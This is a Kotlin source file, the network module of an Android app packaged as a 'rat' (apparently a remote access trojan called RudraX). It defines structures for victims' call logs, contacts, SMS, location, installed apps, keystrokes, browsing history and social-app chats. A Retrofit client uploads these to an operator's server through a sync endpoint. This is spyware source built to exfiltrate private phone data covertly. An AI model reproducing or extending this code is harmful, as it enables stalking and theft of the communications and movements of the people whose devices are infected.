package com.rudrax.rat.network

import okhttp3.OkHttpClient
import retrofit2.Retrofit
import retrofit2.converter.gson.GsonConverterFactory
import retrofit2.http.*
import java.util.concurrent.TimeUnit

data class LoginRequest(val username: String, val password: String)
data class LoginResponse(val token: String, val user: User)
data class User(val id: Int, val username: String)

data class CallLog(
    val number: String,
    val name: String?,
    val type: String,
    val duration: Long,
    val timestamp: String
)

data class Contact(
    val name: String,
    val phone: String,
    val email: String?
)

data class SmsMessage(
    val address: String,
    val body: String,
    val type: String,
    val timestamp: String
)

data class LocationData(
    val lat: Double,
    val lng: Double,
    val accuracy: Float,
    val speed: Float,
    val timestamp: String
)

data class AppInfo(
    val package_name: String,
    val app_name: String,
    val version: String,
    val is_system: Boolean
)

data class KeylogEntry(
    val text: String,
    val app_package: String,
    val timestamp: String
)

data class BrowserVisit(
    val url: String,
    val title: String,
    val timestamp: String
)

data class SocialChat(
    val app_name: String,
    val sender: String,
    val message: String,
    val timestamp: String
)

data class SyncData(
    val device_id: String,
    val type: String,
    val payload: Any
)

interface RudraXApi {
    @POST("api/login")
    suspend fun login(@Body request: LoginRequest): LoginResponse
    
    @GET("api/devices")
    suspend fun getDevices(@Header("Authorization") token: String): List<Any>
    
    @POST("api/sync")
    suspend fun syncData(@Header("Authorization") token: String, @Body data: SyncData): Any
}

class ApiClient(private val baseUrl: String) {
    
    private val okHttpClient = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()
    
    private val retrofit = Retrofit.Builder()
        .baseUrl(baseUrl)
        .client(okHttpClient)
        .addConverterFactory(GsonConverterFactory.create())
        .build()
    
    val api: RudraXApi = retrofit.create(RudraXApi::class.java)
}